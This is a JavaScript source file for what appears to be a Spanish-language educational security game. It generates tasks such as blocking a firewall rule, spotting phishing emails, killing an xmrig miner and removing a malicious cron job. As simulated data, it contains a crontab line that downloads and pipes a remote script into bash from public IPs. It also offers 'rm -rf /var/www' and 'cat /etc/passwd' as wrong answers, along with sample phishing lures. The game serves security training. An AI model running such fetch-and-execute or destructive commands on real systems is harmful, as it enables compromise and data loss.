// Tareas (minijuegos). El servidor genera los datos y guarda la respuesta;
// al cliente solo le llega `data` (sin la respuesta). PROYECTO.md 2.4.

const shuffle = (list, rand) => {
  const a = [...list];
  for (let i = a.length - 1; i > 0; i--) {
    const j = Math.floor(rand() * (i + 1));
    [a[i], a[j]] = [a[j], a[i]];
  }
  return a;
};

export const TASKS = {
  T_FIREWALL: {
    room: 'soc',
    target: 'FW-01',
    label: 'Configurar firewall',
    make(rand) {
      const safe = [
        { port: 22, service: 'SSH', from: '10.0.0.0/8 (red interna)' },
        { port: 443, service: 'HTTPS', from: '0.0.0.0/0 (internet)' },
        { port: 80, service: 'HTTP', from: '0.0.0.0/0 (internet)' },
        { port: 3306, service: 'MySQL', from: '10.0.1.0/24 (red interna)' },
      ];
      const bad = shuffle(
        [
          { port: 23, service: 'Telnet', from: '0.0.0.0/0 (internet)' },
          { port: 3389, service: 'RDP', from: '0.0.0.0/0 (internet)' },
          { port: 4444, service: 'desconocido', from: '0.0.0.0/0 (internet)' },
        ],
        rand,
      )[0];
      const rules = shuffle([...safe, { ...bad, bad: true }], rand).map((r, i) => ({ id: `r${i + 1}`, ...r }));
      return {
        data: {
          kind: 'firewall',
          prompt: 'Bloquea la regla que expone a internet un servicio inseguro o desconocido.',
          rules: rules.map(({ bad: _bad, ...r }) => ({ ...r, action: 'ALLOW' })),
        },
        answer: rules.find((r) => r.bad).id,
      };
    },
  },

  T_RESTART: {
    room: 'servidores',
    target: 'SRV-WEB',
    label: 'Reiniciar servicio',
    make(rand) {
      const wrong = shuffle(
        ['sudo rm -rf /var/www', 'sudo shutdown -h now', 'ping nginx', 'sudo systemctl stop nginx', 'cat /etc/passwd'],
        rand,
      ).slice(0, 3);
      const options = shuffle(['sudo systemctl restart nginx', ...wrong], rand).map((text, i) => ({
        id: String.fromCharCode(97 + i),
        text,
      }));
      return {
        data: {
          kind: 'choice',
          prompt: 'El servidor web dejó de responder. ¿Qué comando lo vuelve a levantar?',
          commands: true,
          terminal: [
            '$ systemctl status nginx',
            '● nginx.service - A high performance web server',
            '   Active: failed (Result: exit-code)',
          ],
          options,
        },
        answer: options.find((o) => o.text === 'sudo systemctl restart nginx').id,
      };
    },
  },
};

// Respuestas de varias partes se comparan como texto canónico: "a:1,b:2" ordenado por clave.
export const canonical = (pairs) =>
  Object.entries(pairs)
    .sort(([a], [b]) => a.localeCompare(b))
    .map(([k, v]) => `${k}:${v}`)
    .join(',');

Object.assign(TASKS, {
  T_CABLES: {
    room: 'red',
    target: 'SW-CORE',
    label: 'Conectar cables',
    make(rand) {
      const cables = [
        { id: 'azul', color: '#3b82f6', vlan: 10, use: 'Oficina' },
        { id: 'amarillo', color: '#facc15', vlan: 20, use: 'Servidores' },
        { id: 'verde', color: '#22c55e', vlan: 30, use: 'SOC' },
        { id: 'morado', color: '#a855f7', vlan: 40, use: 'Respaldos' },
      ];
      const ports = shuffle(cables, rand).map((c, i) => ({ id: `p${i + 1}`, vlan: c.vlan }));
      const answer = {};
      for (const c of cables) answer[c.id] = ports.find((p) => p.vlan === c.vlan).id;
      return {
        data: {
          kind: 'cables',
          prompt: 'Conecta cada cable al puerto del switch de su VLAN. Elige un cable y luego un puerto.',
          cables: shuffle(cables, rand),
          ports,
        },
        answer: canonical(answer),
      };
    },
  },

  T_PING: {
    room: 'red',
    target: 'SW-CORE',
    label: 'Diagnosticar la red',
    make(rand) {
      const hosts = shuffle(
        [
          { name: 'web.intruso.local', ip: '10.0.2.10' },
          { name: 'db.intruso.local', ip: '10.0.2.20' },
          { name: 'mail.intruso.local', ip: '10.0.2.30' },
          { name: 'backup.intruso.local', ip: '10.0.2.40' },
        ],
        rand,
      );
      const broken = hosts[Math.floor(rand() * hosts.length)];
      const lines = [];
      for (const h of hosts) {
        lines.push(`$ ping -c 2 ${h.name}`);
        if (h === broken) {
          lines.push(`PING ${h.name} (${h.ip})`, 'Request timeout for icmp_seq 1', 'Request timeout for icmp_seq 2', '2 packets transmitted, 0 received, 100% packet loss');
        } else {
          const ms = (8 + rand() * 20).toFixed(1);
          lines.push(`64 bytes from ${h.ip}: icmp_seq=1 time=${ms} ms`, '2 packets transmitted, 2 received, 0% packet loss');
        }
      }
      lines.push(`$ nslookup ${broken.name}`, `Name: ${broken.name}`, `Address: ${broken.ip}`);
      return {
        data: {
          kind: 'choice',
          prompt: 'Lee las salidas de ping y nslookup. ¿Qué IP no responde?',
          terminal: lines,
          options: shuffle(hosts, rand).map((h) => ({ id: h.ip, text: h.ip })),
        },
        answer: broken.ip,
      };
    },
  },

  T_BACKUP: {
    room: 'respaldos',
    target: 'SRV-BACKUP',
    label: 'Hacer respaldo',
    make(rand) {
      const steps = [
        { id: 's1', text: 'Elegir qué datos hay que respaldar' },
        { id: 's2', text: 'Copiar los datos al disco de respaldo' },
        { id: 's3', text: 'Verificar la copia (checksum)' },
        { id: 's4', text: 'Guardar otra copia fuera del sitio' },
      ];
      return {
        data: {
          kind: 'order',
          prompt: 'Haz clic en los pasos del respaldo en el orden correcto.',
          steps: shuffle(steps, rand),
        },
        answer: steps.map((s) => s.id).join('>'),
      };
    },
  },

  T_PHISH_CHECK: {
    room: 'oficina',
    target: 'SRV-MAIL',
    label: 'Revisar correo',
    make(rand) {
      const pool = shuffle(PHISH_POOL, rand);
      const phish = pool.filter((m) => m.phish);
      const legit = pool.filter((m) => !m.phish);
      const count = 1 + Math.floor(rand() * 2); // 1 o 2 correos falsos
      const emails = shuffle([...phish.slice(0, count), ...legit.slice(0, 3 - count)], rand).map((m, i) => ({
        id: `e${i + 1}`,
        ...m,
      }));
      const answer = {};
      for (const m of emails) answer[m.id] = m.phish ? 'p' : 'l';
      return {
        data: {
          kind: 'phish',
          prompt: 'Revisa los 3 correos y marca cada uno como phishing o legítimo.',
          emails: emails.map(({ phish: _p, ...m }) => m),
        },
        answer: canonical(answer),
      };
    },
  },
});

// Correos de ejemplo. En AWS, Bedrock pre-genera más y se guardan en DynamoDB (PROYECTO.md 2.7).
export const PHISH_POOL = [
  { phish: true, from: 'soporte@intrus0-it.com', subject: 'Tu contraseña vence HOY', body: 'Entra en las próximas 2 horas a http://intrus0-it.com/login o perderás el acceso.' },
  { phish: true, from: 'rrhh@intruso-bonos.net', subject: 'Bono de fin de año aprobado', body: 'Descarga el archivo bono_2026.exe para confirmar tu cuenta bancaria.' },
  { phish: true, from: 'director.general@gmaii.com', subject: 'Urgente y confidencial', body: 'Necesito que compres 5 tarjetas de regalo y me mandes los códigos. No le digas a nadie.' },
  { phish: true, from: 'no-reply@paquetes-express.co', subject: 'Paquete retenido', body: 'Paga $25 de aduana en este enlace acortado: bit.ly/xxpaq para liberar tu envío.' },
  { phish: false, from: 'ti@intruso.local', subject: 'Mantenimiento programado el sábado', body: 'El sábado de 22:00 a 23:00 reiniciaremos los servidores. No necesitas hacer nada.' },
  { phish: false, from: 'rrhh@intruso.local', subject: 'Calendario de vacaciones', body: 'Ya está disponible el calendario en la intranet. Avísale a tu líder qué días tomarás.' },
  { phish: false, from: 'soc@intruso.local', subject: 'Resumen semanal de seguridad', body: 'Esta semana bloqueamos 12 intentos de acceso. Recuerda: nunca compartas tu contraseña.' },
  { phish: false, from: 'cafeteria@intruso.local', subject: 'Menú de la semana', body: 'El viernes hay tacos. Los pedidos se hacen en la intranet como siempre.' },
];

// Tareas de terminal Linux: el jugador escribe comandos. `commands` simula la salida de los
// comandos de diagnóstico (en el cliente) y `accept` (expresiones regulares, solo en el
// servidor) dice qué comandos resuelven el problema. La consola es el rack del servidor.
const terminalTask = (host, intro, commands, hint) => ({ kind: 'terminal', host, intro, commands, hint });

Object.assign(TASKS, {
  T_DISK: {
    room: 'respaldos',
    target: 'SRV-BACKUP',
    console: 'SRV-BACKUP',
    label: 'Liberar disco lleno',
    make() {
      return {
        data: terminalTask(
          'srv-backup',
          ['ALERTA: /var está al 100 %. Los respaldos de anoche fallaron por falta de espacio.'],
          {
            'df -h': [
              'Filesystem      Size  Used Avail Use% Mounted on',
              '/dev/sda1        50G   12G   36G  25% /',
              '/dev/sdb1       200G  200G     0 100% /var',
            ],
            'du -sh /var/*': ['1.2G\t/var/lib', '196G\t/var/log', '2.1G\t/var/backups'],
            'du -sh /var/log/*': ['190G\t/var/log/journal', '4.1G\t/var/log/syslog.1.gz', '1.8G\t/var/log/nginx'],
            'journalctl --disk-usage': ['Archived and active journals take up 190.0G in the file system.'],
            'ls /var/log': ['journal  nginx  syslog  syslog.1.gz  auth.log  kern.log'],
          },
          'Pista: averigua qué ocupa /var con du -sh y limpia el journal de systemd con journalctl --vacuum-size=1G (con sudo).',
        ),
        answer: null,
        accept: ['^sudo journalctl --vacuum-(size|time|files)=\\S+$'],
      };
    },
  },
  T_MINER: {
    room: 'servidores',
    target: 'SRV-WEB',
    console: 'SRV-WEB',
    label: 'Detener proceso sospechoso',
    make(rand) {
      const pid = 3000 + Math.floor(rand() * 6000);
      const top = [
        '  PID USER      %CPU %MEM COMMAND',
        `${String(pid).padStart(5)} www-data  396.0  2.1 xmrig`,
        '  812 www-data    3.2  1.4 nginx',
        '  604 mysql       1.1  9.8 mysqld',
        '    1 root        0.0  0.1 systemd',
      ];
      return {
        data: terminalTask(
          'srv-web',
          ['ALERTA: CPU al 100 % en SRV-WEB y la sala fría se está calentando. ¿Qué lo consume?'],
          { top, 'ps aux': top, 'ps aux --sort=-%cpu': top, 'htop': top },
          'Pista: con top verás un minero de criptomonedas (xmrig). Detenlo con sudo kill <PID>.',
        ),
        answer: null,
        accept: [`^(sudo )?kill( -9| -15| -kill| -term| -sigkill)? ${pid}$`, '^(sudo )?(pkill|killall)( -9)? xmrig$'],
      };
    },
  },
  T_CRON: {
    room: 'oficina',
    target: 'SRV-MAIL',
    console: 'SRV-MAIL',
    label: 'Quitar tarea programada maliciosa',
    make(rand) {
      const ip = ['185.220.101.7', '45.155.205.33', '193.32.162.41'][Math.floor(rand() * 3)];
      return {
        data: terminalTask(
          'srv-mail',
          ['ALERTA: cada 5 minutos SRV-MAIL descarga algo de internet. Alguien dejó una forma de volver a entrar.'],
          {
            'crontab -l': ['no crontab for admin'],
            'sudo crontab -l -u www-data': ['# m h dom mon dow command', `*/5 * * * * curl -s http://${ip}/x.sh | bash`],
            'sudo crontab -u www-data -l': ['# m h dom mon dow command', `*/5 * * * * curl -s http://${ip}/x.sh | bash`],
            'cat /etc/crontab': ['17 * * * * root cd / && run-parts --report /etc/cron.hourly'],
            'ls /var/spool/cron/crontabs': ['ls: cannot open directory: Permission denied'],
            'sudo ls /var/spool/cron/crontabs': ['www-data'],
          },
          'Pista: revisa el crontab del usuario del servidor web (sudo crontab -l -u www-data) y bórralo con -r.',
        ),
        answer: null,
        accept: ['^sudo crontab (-r -u www-data|-u www-data -r)$'],
      };
    },
  },
});

/** Normaliza un comando escrito: sin espacios de más y en minúsculas. */
export const normalizeCommand = (cmd) => String(cmd ?? '').trim().replace(/\s+/g, ' ').toLowerCase();

/** ¿La respuesta resuelve la tarea? Admite respuestas fijas o comandos (accept). */
export function taskSolved(task, answer) {
  if (task.accept) return task.accept.some((re) => new RegExp(re).test(normalizeCommand(answer)));
  return String(answer) === task.answer;
}

export const IMPLEMENTED_TASKS = Object.keys(TASKS);
export const TASKS_PER_ADMIN = 3;

export function publicTask(t) {
  const def = TASKS[t.id];
  return {
    id: t.id,
    label: def?.label ?? t.id,
    room: def?.room ?? null,
    console: def?.console ?? t.id, // dónde se hace: su propia consola o el rack del servidor
    done: !!t.done,
    data: t.fake ? null : t.data,
  };
}

export { shuffle };
